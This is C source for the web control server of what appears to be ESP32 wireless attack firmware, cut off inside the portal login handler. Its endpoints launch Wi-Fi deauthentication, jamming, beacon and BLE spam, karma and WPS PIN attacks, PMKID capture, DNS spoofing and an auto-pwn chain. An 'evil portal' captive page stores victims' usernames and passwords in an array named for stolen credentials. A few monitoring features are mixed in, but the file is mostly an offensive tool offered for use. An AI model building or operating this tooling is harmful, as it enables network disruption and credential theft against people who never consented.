#include "web_server.h"
#include "auto_pwn.h"
#include "beacon_spam.h"
#include "ble_scanner.h"
#include "ble_spam.h"
#include "dns_spoof.h"
#include "ids_monitor.h"
#include "karma_attack.h"
#include "packet_monitor.h"
#include "pmkid_capture.h"
#include "power_mgr.h"
#include "probe_monitor.h"
#include "rogue_ap.h"
#include "settings_mgr.h"
#include "wifi_deauth.h"
#include "wifi_jammer.h"
#include "wifi_manager.h"
#include "wifi_scanner.h"
#include "wps_attack.h"

#define INDEX_HTML_PATH "/spiffs/index.html"

#include "cJSON.h"
#include "esp_chip_info.h"
#include "esp_http_server.h"
#include "esp_log.h"
#include "esp_spiffs.h"
#include "esp_timer.h"

#include <stdbool.h>
#include <string.h>
#include <sys/stat.h>

static const char *TAG = "web_srv";
static httpd_handle_t s_server = NULL;

/* ─── Helper: send JSON response ───────────────────────────────────── */
static esp_err_t send_json(httpd_req_t *req, cJSON *json) {
  char *str = cJSON_PrintUnformatted(json);
  httpd_resp_set_type(req, "application/json");
  httpd_resp_set_hdr(req, "Access-Control-Allow-Origin", "*");
  httpd_resp_sendstr(req, str);
  free(str);
  cJSON_Delete(json);
  return ESP_OK;
}

/* ─── Helper: get content type from file extension ─────────────────── */
static const char *get_content_type(const char *path) {
  if (strstr(path, ".html"))
    return "text/html";
  if (strstr(path, ".css"))
    return "text/css";
  if (strstr(path, ".js"))
    return "application/javascript";
  if (strstr(path, ".json"))
    return "application/json";
  if (strstr(path, ".png"))
    return "image/png";
  if (strstr(path, ".ico"))
    return "image/x-icon";
  if (strstr(path, ".svg"))
    return "image/svg+xml";
  return "text/plain";
}

/* ─── SPIFFS file serving ──────────────────────────────────────────── */
static esp_err_t serve_file(httpd_req_t *req, const char *filepath) {
  char fullpath[128];
  snprintf(fullpath, sizeof(fullpath), "/spiffs%s", filepath);

  struct stat st;
  if (stat(fullpath, &st) != 0) {
    ESP_LOGW(TAG, "File not found: %s", fullpath);
    httpd_resp_send_404(req);
    return ESP_FAIL;
  }

  FILE *f = fopen(fullpath, "r");
  if (!f) {
    httpd_resp_send_404(req);
    return ESP_FAIL;
  }

  httpd_resp_set_type(req, get_content_type(filepath));
  httpd_resp_set_hdr(req, "Cache-Control", "max-age=3600");

  char buf[512];
  size_t read_bytes;
  while ((read_bytes = fread(buf, 1, sizeof(buf), f)) > 0) {
    httpd_resp_send_chunk(req, buf, read_bytes);
  }
  fclose(f);
  httpd_resp_send_chunk(req, NULL, 0);

  return ESP_OK;
}

/* ─── GET / → index.html ───────────────────────────────────────────── */
static esp_err_t root_handler(httpd_req_t *req) {
  return serve_file(req, "/index.html");
}

/* ─── GET /style.css ───────────────────────────────────────────────── */
static esp_err_t css_handler(httpd_req_t *req) {
  return serve_file(req, "/style.css");
}

/* ─── GET /app.js ──────────────────────────────────────────────────── */
static esp_err_t js_handler(httpd_req_t *req) {
  return serve_file(req, "/app.js");
}

/* ========================================================================= */
/*                              BLE SPAMMER                                 */
/* ========================================================================= */

static esp_err_t api_blespam_start(httpd_req_t *req) {
  esp_err_t err = ble_spam_start();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", err == ESP_OK);
  return send_json(req, obj);
}

static esp_err_t api_blespam_stop(httpd_req_t *req) {
  esp_err_t err = ble_spam_stop();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", err == ESP_OK);
  return send_json(req, obj);
}

static esp_err_t api_blespam_status(httpd_req_t *req) {
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "running", ble_spam_is_running());
  return send_json(req, obj);
}

/* ========================================================================= */
/*                                IDS MONITOR                               */
/* ========================================================================= */

static esp_err_t api_ids_status(httpd_req_t *req) {
  char desc[128] = {0};
  bool alert = ids_monitor_get_alert(desc, sizeof(desc));

  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "alert", alert);
  if (alert) {
    cJSON_AddStringToObject(obj, "description", desc);
  }
  return send_json(req, obj);
}

/* ========================================================================= */
/*                              AUTO-PWN CHAIN                              */
/* ========================================================================= */

static esp_err_t api_autopwn_start(httpd_req_t *req) {
  char buf[256];
  int ret, remaining = req->content_len;

  if (remaining >= sizeof(buf)) {
    httpd_resp_send_err(req, HTTPD_400_BAD_REQUEST, "Payload too large");
    return ESP_FAIL;
  }
  if ((ret = httpd_req_recv(req, buf, remaining)) <= 0) {
    if (ret == HTTPD_SOCK_ERR_TIMEOUT)
      httpd_resp_send_408(req);
    return ESP_FAIL;
  }
  buf[ret] = '\0';

  cJSON *root = cJSON_Parse(buf);
  if (!root) {
    httpd_resp_send_err(req, HTTPD_400_BAD_REQUEST, "Invalid JSON");
    return ESP_FAIL;
  }

  uint8_t target_bssid[6] = {0};
  uint8_t channel = 1;

  cJSON *bssid = cJSON_GetObjectItem(root, "bssid");
  cJSON *chan = cJSON_GetObjectItem(root, "channel");

  if (bssid && cJSON_IsString(bssid)) {
    unsigned int mac[6];
    if (sscanf(bssid->valuestring, "%x:%x:%x:%x:%x:%x", &mac[0], &mac[1],
               &mac[2], &mac[3], &mac[4], &mac[5]) == 6) {
      for (int i = 0; i < 6; i++)
        target_bssid[i] = (uint8_t)mac[i];
    }
  }

  if (chan && cJSON_IsNumber(chan)) {
    channel = chan->valueint;
  }

  esp_err_t err = auto_pwn_start(target_bssid, channel);
  cJSON_Delete(root);

  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", err == ESP_OK);
  return send_json(req, obj);
}

static esp_err_t api_autopwn_stop(httpd_req_t *req) {
  esp_err_t err = auto_pwn_stop();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", err == ESP_OK);
  return send_json(req, obj);
}

static esp_err_t api_autopwn_status(httpd_req_t *req) {
  autopwn_state_t state = auto_pwn_get_state();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddNumberToObject(obj, "state", (int)state);
  return send_json(req, obj);
}

/* ========================================================================= */
/*                           HID BADUSB EXECUTOR                            */
/* ========================================================================= */

static esp_err_t api_hid_execute(httpd_req_t *req) {
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", false);
  cJSON_AddStringToObject(obj, "error", "HID BadUSB not available on this board");
  return send_json(req, obj);
}

static esp_err_t api_hid_status(httpd_req_t *req) {
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "running", false);
  cJSON_AddNumberToObject(obj, "progress", 0);
  cJSON_AddStringToObject(obj, "error", "HID BadUSB not available on this board");
  return send_json(req, obj);
}

/* ========================================================================= */
/*                           WIFI KARMA ATTACK                              */
/* ========================================================================= */

static esp_err_t api_karma_start(httpd_req_t *req) {
  karma_attack_start();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  return send_json(req, obj);
}

static esp_err_t api_karma_stop(httpd_req_t *req) {
  karma_attack_stop();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  return send_json(req, obj);
}

static esp_err_t api_karma_status(httpd_req_t *req) {
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "running", karma_attack_is_running());
  return send_json(req, obj);
}

/* ========================================================================= */
/*                           PMKID CAPTURE                                  */
/* ========================================================================= */

static esp_err_t api_pmkid_start(httpd_req_t *req) {
  char buf[256] = {0};
  int ret = httpd_req_recv(req, buf, sizeof(buf) - 1);

  uint8_t bssid[6] = {0};
  uint8_t *bssid_ptr = NULL;
  uint8_t channel = 0;

  if (ret > 0) {
    cJSON *body = cJSON_Parse(buf);
    if (body) {
      cJSON *j_bssid = cJSON_GetObjectItem(body, "bssid");
      if (j_bssid && cJSON_IsString(j_bssid)) {
        unsigned int mac[6];
        if (sscanf(j_bssid->valuestring, "%x:%x:%x:%x:%x:%x", &mac[0], &mac[1],
                   &mac[2], &mac[3], &mac[4], &mac[5]) == 6) {
          for (int i = 0; i < 6; i++)
            bssid[i] = (uint8_t)mac[i];
          bssid_ptr = bssid;
        }
      }
      cJSON *j_ch = cJSON_GetObjectItem(body, "channel");
      if (j_ch && cJSON_IsNumber(j_ch))
        channel = (uint8_t)j_ch->valueint;
      cJSON_Delete(body);
    }
  }

  pmkid_capture_start(bssid_ptr, channel);
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  return send_json(req, obj);
}

static esp_err_t api_pmkid_stop(httpd_req_t *req) {
  pmkid_capture_stop();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  return send_json(req, obj);
}

static esp_err_t api_pmkid_status(httpd_req_t *req) {
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "running", pmkid_capture_is_running());
  cJSON *results = pmkid_capture_get_results();
  cJSON_AddItemToObject(obj, "results", results);
  return send_json(req, obj);
}

static esp_err_t api_pmkid_clear(httpd_req_t *req) {
  pmkid_capture_clear();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  return send_json(req, obj);
}

/* ═══════════════ API ENDPOINTS ═══════════════════════════════════════ */

/* GET /api/system/info */
static esp_err_t api_system_info(httpd_req_t *req) {
  cJSON *obj = cJSON_CreateObject();

  /* Chip info */
  esp_chip_info_t chip;
  esp_chip_info(&chip);
  cJSON_AddStringToObject(obj, "chip", "ESP32-S3");
  cJSON_AddNumberToObject(obj, "cores", chip.cores);
  cJSON_AddNumberToObject(obj, "revision", chip.revision);

  /* Memory */
  cJSON_AddNumberToObject(obj, "freeHeap", (double)esp_get_free_heap_size());
  cJSON_AddNumberToObject(obj, "minFreeHeap",
                          (double)esp_get_minimum_free_heap_size());
  cJSON_AddNumberToObject(obj, "totalHeap",
                          (double)heap_caps_get_total_size(MALLOC_CAP_DEFAULT));

  /* PSRAM */
  size_t psram_total = heap_caps_get_total_size(MALLOC_CAP_SPIRAM);
  size_t psram_free = heap_caps_get_free_size(MALLOC_CAP_SPIRAM);
  cJSON_AddNumberToObject(obj, "psramTotal", (double)psram_total);
  cJSON_AddNumberToObject(obj, "psramFree", (double)psram_free);

  /* Uptime */
  int64_t uptime_us = esp_timer_get_time();
  cJSON_AddNumberToObject(obj, "uptimeMs", (double)uptime_us / 1000.0);

  /* Connected stations */
  cJSON_AddNumberToObject(obj, "connectedStations",
                          wifi_manager_get_sta_count());

  /* Tool status */
  cJSON_AddBoolToObject(obj, "packetMonitorRunning",
                        packet_monitor_is_running());
  cJSON_AddBoolToObject(obj, "probeMonitorRunning", probe_monitor_is_running());
  cJSON_AddBoolToObject(obj, "deauthRunning", wifi_deauth_is_running());
  cJSON_AddBoolToObject(obj, "beaconSpamRunning", beacon_spam_is_running());
  cJSON_AddBoolToObject(obj, "jammerRunning", wifi_jammer_is_running());
  cJSON_AddBoolToObject(obj, "rogueApRunning", rogue_ap_is_running());
  cJSON_AddBoolToObject(obj, "wpsAttackRunning", wps_attack_is_running());

  return send_json(req, obj);
}

/* GET /api/wifi/scan */
static esp_err_t api_wifi_scan(httpd_req_t *req) {
  cJSON *results = wifi_scanner_scan();
  cJSON *wrapper = cJSON_CreateObject();
  cJSON_AddItemToObject(wrapper, "networks", results);
  return send_json(req, wrapper);
}

/* GET /api/ble/scan */
static esp_err_t api_ble_scan(httpd_req_t *req) {
  cJSON *results = ble_scanner_scan();
  cJSON *wrapper = cJSON_CreateObject();
  cJSON_AddItemToObject(wrapper, "devices", results);
  return send_json(req, wrapper);
}

/* GET /api/packets/stats */
static esp_err_t api_packets_stats(httpd_req_t *req) {
  cJSON *stats = packet_monitor_get_stats();
  return send_json(req, stats);
}

/* POST /api/packets/start */
static esp_err_t api_packets_start(httpd_req_t *req) {
  char buf[256] = {0};
  int ret = httpd_req_recv(req, buf, sizeof(buf) - 1);
  bool save_pcap = false;

  if (ret > 0) {
    cJSON *body = cJSON_Parse(buf);
    if (body) {
      cJSON *j_pcap = cJSON_GetObjectItem(body, "savePcap");
      if (j_pcap && cJSON_IsBool(j_pcap)) {
        save_pcap = cJSON_IsTrue(j_pcap);
      }
      cJSON_Delete(body);
    }
  }

  packet_monitor_start(save_pcap);
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  cJSON_AddStringToObject(obj, "message", "Packet monitor started");
  return send_json(req, obj);
}

/* GET /api/packets/download */
static esp_err_t api_packets_download(httpd_req_t *req) {
  httpd_resp_set_type(req, "application/vnd.tcpdump.pcap");
  httpd_resp_set_hdr(req, "Content-Disposition",
                     "attachment; filename=\"capture.pcap\"");
  return serve_file(req, "/capture.pcap");
}

/* POST /api/packets/stop */
static esp_err_t api_packets_stop(httpd_req_t *req) {
  packet_monitor_stop();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  cJSON_AddStringToObject(obj, "message", "Packet monitor stopped");
  return send_json(req, obj);
}

/* POST /api/deauth/start */
static esp_err_t api_deauth_start(httpd_req_t *req) {
  /* Read POST body for target info */
  char buf[256] = {0};
  int ret = httpd_req_recv(req, buf, sizeof(buf) - 1);
  if (ret <= 0) {
    /* No body - use defaults */
    wifi_deauth_start(NULL, NULL, 0);
  } else {
    cJSON *body = cJSON_Parse(buf);
    if (body) {
      uint8_t bssid[6] = {0};
      uint8_t client_mac[6] = {0};
      uint8_t channel = 0;
      bool has_bssid = false;
      bool has_client = false;

      cJSON *j_bssid = cJSON_GetObjectItem(body, "bssid");
      if (j_bssid && cJSON_IsString(j_bssid)) {
        /* Parse MAC address string */
        const char *mac = j_bssid->valuestring;
        int values[6];
        if (sscanf(mac, "%x:%x:%x:%x:%x:%x", &values[0], &values[1], &values[2],
                   &values[3], &values[4], &values[5]) == 6) {
          for (int i = 0; i < 6; i++)
            bssid[i] = (uint8_t)values[i];
          has_bssid = true;
        }
      }

      cJSON *j_client = cJSON_GetObjectItem(body, "client_mac");
      if (j_client && cJSON_IsString(j_client)) {
        const char *cmac = j_client->valuestring;
        int cvalues[6];
        if (sscanf(cmac, "%x:%x:%x:%x:%x:%x", &cvalues[0], &cvalues[1],
                   &cvalues[2], &cvalues[3], &cvalues[4], &cvalues[5]) == 6) {
          for (int i = 0; i < 6; i++)
            client_mac[i] = (uint8_t)cvalues[i];
          has_client = true;
        }
      }

      cJSON *j_ch = cJSON_GetObjectItem(body, "channel");
      if (j_ch && cJSON_IsNumber(j_ch)) {
        channel = (uint8_t)j_ch->valueint;
      }

      wifi_deauth_start(has_bssid ? bssid : NULL,
                        has_client ? client_mac : NULL, channel);
      cJSON_Delete(body);
    } else {
      wifi_deauth_start(NULL, NULL, 0);
    }
  }

  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  cJSON_AddStringToObject(obj, "message", "Deauth started");
  return send_json(req, obj);
}

/* POST /api/deauth/stop */
static esp_err_t api_deauth_stop(httpd_req_t *req) {
  wifi_deauth_stop();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  cJSON_AddNumberToObject(obj, "framesSent", wifi_deauth_get_count());
  return send_json(req, obj);
}

/* POST /api/beacon/start */
static esp_err_t api_beacon_start(httpd_req_t *req) {
  char buf[256] = {0};
  int ret = httpd_req_recv(req, buf, sizeof(buf) - 1);
  bool is_rickroll = false;

  if (ret > 0) {
    cJSON *body = cJSON_Parse(buf);
    if (body) {
      cJSON *j_rickroll = cJSON_GetObjectItem(body, "rickroll");
      if (j_rickroll && cJSON_IsBool(j_rickroll)) {
        is_rickroll = cJSON_IsTrue(j_rickroll);
      }
      cJSON_Delete(body);
    }
  }

  beacon_spam_start(is_rickroll);
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  cJSON_AddStringToObject(obj, "message", "Beacon spam started");
  return send_json(req, obj);
}

/* POST /api/beacon/stop */
static esp_err_t api_beacon_stop(httpd_req_t *req) {
  beacon_spam_stop();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  cJSON_AddNumberToObject(obj, "beaconsSent", beacon_spam_get_count());
  return send_json(req, obj);
}

/* GET /api/deauth/status */
static esp_err_t api_deauth_status(httpd_req_t *req) {
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "running", wifi_deauth_is_running());
  cJSON_AddNumberToObject(obj, "framesSent", wifi_deauth_get_count());
  return send_json(req, obj);
}

/* GET /api/beacon/status */
static esp_err_t api_beacon_status(httpd_req_t *req) {
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "running", beacon_spam_is_running());
  cJSON_AddNumberToObject(obj, "beaconsSent", beacon_spam_get_count());
  return send_json(req, obj);
}

/* GET /api/probes/stats */
static esp_err_t api_probes_stats(httpd_req_t *req) {
  cJSON *results = probe_monitor_get_results();
  return send_json(req, results);
}

/* POST /api/probes/start */
static esp_err_t api_probes_start(httpd_req_t *req) {
  probe_monitor_start();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  return send_json(req, obj);
}

/* POST /api/probes/stop */
static esp_err_t api_probes_stop(httpd_req_t *req) {
  probe_monitor_stop();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  return send_json(req, obj);
}

/* POST /api/probes/clear */
static esp_err_t api_probes_clear(httpd_req_t *req) {
  probe_monitor_clear();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  return send_json(req, obj);
}

/* GET /api/probes/status */
static esp_err_t api_probes_status(httpd_req_t *req) {
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "running", probe_monitor_is_running());
  return send_json(req, obj);
}

/* ═══════════════ SETTINGS & NETWORK CORE ════════════════════════════ */

/* GET /api/system/clients */
static esp_err_t api_system_clients(httpd_req_t *req) {
  wifi_client_info_t clients[16];
  int count = wifi_manager_get_clients(clients, 16);

  cJSON *arr = cJSON_CreateArray();
  for (int i = 0; i < count; i++) {
    cJSON *obj = cJSON_CreateObject();
    char mac_str[18];
    snprintf(mac_str, sizeof(mac_str), "%02X:%02X:%02X:%02X:%02X:%02X",
             clients[i].mac[0], clients[i].mac[1], clients[i].mac[2],
             clients[i].mac[3], clients[i].mac[4], clients[i].mac[5]);
    cJSON_AddStringToObject(obj, "mac", mac_str);
    cJSON_AddItemToArray(arr, obj);
  }
  return send_json(req, arr);
}

/* POST /api/system/mac/randomize */
static esp_err_t api_mac_randomize(httpd_req_t *req) {
  wifi_manager_randomize_mac();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  return send_json(req, obj);
}

/* POST /api/system/reboot */
static esp_err_t api_system_reboot(httpd_req_t *req) {
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  send_json(req, obj);
  vTaskDelay(pdMS_TO_TICKS(500));
  esp_restart();
  return ESP_OK;
}

/* POST /api/system/poweroff */
static esp_err_t api_system_poweroff(httpd_req_t *req) {
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  cJSON_AddStringToObject(obj, "message", "Entering deep sleep...");
  send_json(req, obj);
  vTaskDelay(pdMS_TO_TICKS(500));
  power_mgr_shutdown();
  return ESP_OK;
}

/* ========================================================================= */
/*                            WIFI JAMMER                                   */
/* ========================================================================= */

static esp_err_t api_jammer_start(httpd_req_t *req) {
  char buf[256] = {0};
  int ret = httpd_req_recv(req, buf, sizeof(buf) - 1);

  jammer_mode_t mode = JAMMER_MODE_DEAUTH_ALL;
  uint16_t dwell_ms = 50;

  if (ret > 0) {
    cJSON *body = cJSON_Parse(buf);
    if (body) {
      cJSON *j_mode = cJSON_GetObjectItem(body, "mode");
      if (j_mode && cJSON_IsNumber(j_mode))
        mode = (jammer_mode_t)j_mode->valueint;
      cJSON *j_dwell = cJSON_GetObjectItem(body, "dwellMs");
      if (j_dwell && cJSON_IsNumber(j_dwell))
        dwell_ms = (uint16_t)j_dwell->valueint;
      cJSON_Delete(body);
    }
  }

  esp_err_t err = wifi_jammer_start(mode, dwell_ms);
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", err == ESP_OK);
  return send_json(req, obj);
}

static esp_err_t api_jammer_stop(httpd_req_t *req) {
  wifi_jammer_stop();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  return send_json(req, obj);
}

static esp_err_t api_jammer_status(httpd_req_t *req) {
  cJSON *stats = wifi_jammer_get_stats();
  return send_json(req, stats);
}

/* ========================================================================= */
/*                          ROGUE AP DETECTOR                               */
/* ========================================================================= */

static esp_err_t api_rogueap_scan(httpd_req_t *req) {
  rogue_ap_scan_start();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  return send_json(req, obj);
}

static esp_err_t api_rogueap_stop(httpd_req_t *req) {
  rogue_ap_scan_stop();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  return send_json(req, obj);
}

static esp_err_t api_rogueap_results(httpd_req_t *req) {
  cJSON *results = rogue_ap_get_results();
  return send_json(req, results);
}

/* ========================================================================= */
/*                          WPS PIN ATTACK                                  */
/* ========================================================================= */

static esp_err_t api_wps_start(httpd_req_t *req) {
  char buf[256] = {0};
  int ret = httpd_req_recv(req, buf, sizeof(buf) - 1);
  if (ret <= 0) {
    httpd_resp_send_err(req, HTTPD_400_BAD_REQUEST, "Missing body");
    return ESP_FAIL;
  }

  cJSON *body = cJSON_Parse(buf);
  if (!body) {
    httpd_resp_send_err(req, HTTPD_400_BAD_REQUEST, "Invalid JSON");
    return ESP_FAIL;
  }

  uint8_t bssid[6] = {0};
  uint8_t channel = 1;

  cJSON *j_bssid = cJSON_GetObjectItem(body, "bssid");
  if (j_bssid && cJSON_IsString(j_bssid)) {
    unsigned int mac[6];
    if (sscanf(j_bssid->valuestring, "%x:%x:%x:%x:%x:%x",
               &mac[0], &mac[1], &mac[2], &mac[3], &mac[4], &mac[5]) == 6) {
      for (int i = 0; i < 6; i++) bssid[i] = (uint8_t)mac[i];
    }
  }

  cJSON *j_ch = cJSON_GetObjectItem(body, "channel");
  if (j_ch && cJSON_IsNumber(j_ch)) channel = (uint8_t)j_ch->valueint;
  cJSON_Delete(body);

  esp_err_t err = wps_attack_start(bssid, channel);
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", err == ESP_OK);
  return send_json(req, obj);
}

static esp_err_t api_wps_stop(httpd_req_t *req) {
  wps_attack_stop();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  return send_json(req, obj);
}

static esp_err_t api_wps_status(httpd_req_t *req) {
  cJSON *status = wps_attack_get_status();
  return send_json(req, status);
}

/* ========================================================================= */
/*                        DNS SPOOFING MANAGEMENT                           */
/* ========================================================================= */

/* GET /api/dns/rules */
static esp_err_t api_dns_rules_get(httpd_req_t *req) {
  cJSON *rules = dns_spoof_get_rules();
  return send_json(req, rules);
}

/* POST /api/dns/rules — add a new rule */
static esp_err_t api_dns_rules_add(httpd_req_t *req) {
  char buf[256] = {0};
  int ret = httpd_req_recv(req, buf, sizeof(buf) - 1);
  if (ret <= 0) {
    httpd_resp_send_err(req, HTTPD_400_BAD_REQUEST, "Missing body");
    return ESP_FAIL;
  }

  cJSON *body = cJSON_Parse(buf);
  if (!body) {
    httpd_resp_send_err(req, HTTPD_400_BAD_REQUEST, "Invalid JSON");
    return ESP_FAIL;
  }

  cJSON *j_domain = cJSON_GetObjectItem(body, "domain");
  cJSON *j_ip = cJSON_GetObjectItem(body, "targetIp");

  if (!j_domain || !cJSON_IsString(j_domain) || !j_ip || !cJSON_IsString(j_ip)) {
    cJSON_Delete(body);
    httpd_resp_send_err(req, HTTPD_400_BAD_REQUEST, "Missing domain or targetIp");
    return ESP_FAIL;
  }

  esp_err_t err = dns_spoof_add_rule(j_domain->valuestring, j_ip->valuestring);
  cJSON_Delete(body);

  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", err == ESP_OK);
  return send_json(req, obj);
}

/* POST /api/dns/rules/delete — remove a rule */
static esp_err_t api_dns_rules_delete(httpd_req_t *req) {
  char buf[128] = {0};
  int ret = httpd_req_recv(req, buf, sizeof(buf) - 1);
  if (ret <= 0) {
    httpd_resp_send_err(req, HTTPD_400_BAD_REQUEST, "Missing body");
    return ESP_FAIL;
  }

  cJSON *body = cJSON_Parse(buf);
  if (!body) {
    httpd_resp_send_err(req, HTTPD_400_BAD_REQUEST, "Invalid JSON");
    return ESP_FAIL;
  }

  cJSON *j_domain = cJSON_GetObjectItem(body, "domain");
  if (!j_domain || !cJSON_IsString(j_domain)) {
    cJSON_Delete(body);
    httpd_resp_send_err(req, HTTPD_400_BAD_REQUEST, "Missing domain");
    return ESP_FAIL;
  }

  esp_err_t err = dns_spoof_remove_rule(j_domain->valuestring);
  cJSON_Delete(body);

  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", err == ESP_OK);
  return send_json(req, obj);
}

/* GET /api/dns/log */
static esp_err_t api_dns_log_get(httpd_req_t *req) {
  cJSON *log = dns_spoof_get_log();
  return send_json(req, log);
}

/* POST /api/dns/log/clear */
static esp_err_t api_dns_log_clear(httpd_req_t *req) {
  dns_spoof_clear_log();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  return send_json(req, obj);
}

/* GET /api/settings */
static esp_err_t api_settings_get(httpd_req_t *req) {
  const app_settings_t *s = settings_get();
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddStringToObject(obj, "ap_ssid", s->ap_ssid);
  cJSON_AddStringToObject(obj, "ap_password", s->ap_password);
  cJSON_AddNumberToObject(obj, "ap_channel", s->ap_channel);
  cJSON_AddBoolToObject(obj, "evil_portal_enabled", s->evil_portal_enabled);
  cJSON_AddBoolToObject(obj, "auto_randomize_mac", s->auto_randomize_mac);
  cJSON_AddStringToObject(obj, "portal_template", s->portal_template);
  return send_json(req, obj);
}

/* POST /api/settings */
static esp_err_t api_settings_set(httpd_req_t *req) {
  char buf[256];
  int ret, remaining = req->content_len;

  if (remaining >= sizeof(buf)) {
    httpd_resp_send_err(req, HTTPD_400_BAD_REQUEST, "Payload too large");
    return ESP_FAIL;
  }
  if ((ret = httpd_req_recv(req, buf, remaining)) <= 0) {
    if (ret == HTTPD_SOCK_ERR_TIMEOUT)
      httpd_resp_send_408(req);
    return ESP_FAIL;
  }
  buf[ret] = '\0';

  cJSON *root = cJSON_Parse(buf);
  if (!root) {
    httpd_resp_send_err(req, HTTPD_400_BAD_REQUEST, "Invalid JSON");
    return ESP_FAIL;
  }

  app_settings_t s;
  memcpy(&s, settings_get(), sizeof(app_settings_t));

  cJSON *ssid = cJSON_GetObjectItem(root, "ap_ssid");
  if (ssid && cJSON_IsString(ssid)) {
    strncpy(s.ap_ssid, ssid->valuestring, MAX_SSID_LEN);
    s.ap_ssid[MAX_SSID_LEN] = '\0';
  }

  cJSON *pwd = cJSON_GetObjectItem(root, "ap_password");
  if (pwd && cJSON_IsString(pwd)) {
    strncpy(s.ap_password, pwd->valuestring, MAX_PASS_LEN);
    s.ap_password[MAX_PASS_LEN] = '\0';
  }

  cJSON *channel = cJSON_GetObjectItem(root, "ap_channel");
  if (channel && cJSON_IsNumber(channel))
    s.ap_channel = channel->valueint;

  cJSON *evil = cJSON_GetObjectItem(root, "evil_portal_enabled");
  if (evil && cJSON_IsBool(evil))
    s.evil_portal_enabled = cJSON_IsTrue(evil);

  cJSON *rnd = cJSON_GetObjectItem(root, "auto_randomize_mac");
  if (rnd && cJSON_IsBool(rnd))
    s.auto_randomize_mac = cJSON_IsTrue(rnd);

  cJSON *tpl = cJSON_GetObjectItem(root, "portal_template");
  if (tpl && cJSON_IsString(tpl)) {
    strncpy(s.portal_template, tpl->valuestring, sizeof(s.portal_template) - 1);
    s.portal_template[sizeof(s.portal_template) - 1] = '\0';
  }

  settings_save(&s);
  cJSON_Delete(root);

  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "success", true);
  return send_json(req, obj);
}

/* ═══════════════ EVIL PORTAL (CAPTIVE PORTAL) ═════════════════════════ */
#define MAX_STOLEN_CREDS 10
typedef struct {
  char username[64];
  char password[64];
} stolen_cred_t;

static stolen_cred_t s_stolen_creds[MAX_STOLEN_CREDS];
static int s_stolen_count = 0;

static esp_err_t portal_handler(httpd_req_t *req) {
  const app_settings_t *s = settings_get();
  return serve_file(req, s->portal_template);
}

static esp_err_t captive_redirect_handler(httpd_req_t *req) {
  const app_settings_t *s = settings_get();
  httpd_resp_set_status(req, "302 Found");
  
  if (s->evil_portal_enabled) {
    /* Captive portals expect a 302 redirect to trigger the mini-browser */
    httpd_resp_set_hdr(req, "Location", "http://192.168.4.1/portal.html");
  } else {
    /* Redirect directly to the Admin Dashboard (Web Tool) */
    httpd_resp_set_hdr(req, "Location", "http://192.168.4.1/");
  }
  
  httpd_resp_send(req, NULL, 0);
  return ESP_OK;
}

/* POST /api/portal/login */
static esp_err_t api_portal_login(httpd_req_t *req) {
  char buf[256];
  int ret, remaining = req->content_len;

  if (remaining >= sizeof(buf)) {
    httpd_resp_send_err(req, HTTPD_400_BAD_REQUEST, "Payload too large");
    return ESP_FAIL;
  }
  if ((ret = httpd_req_recv(req, buf, remaining)) <= 0) {
    if (ret == HTTPD_SOCK_ERR_TIMEOUT)
      httpd_resp_send_408(req);
    return ESP_FAIL;
  }
  buf[ret] = '\0';

  cJSON *root = cJSON_Parse(buf);
  if (root) {
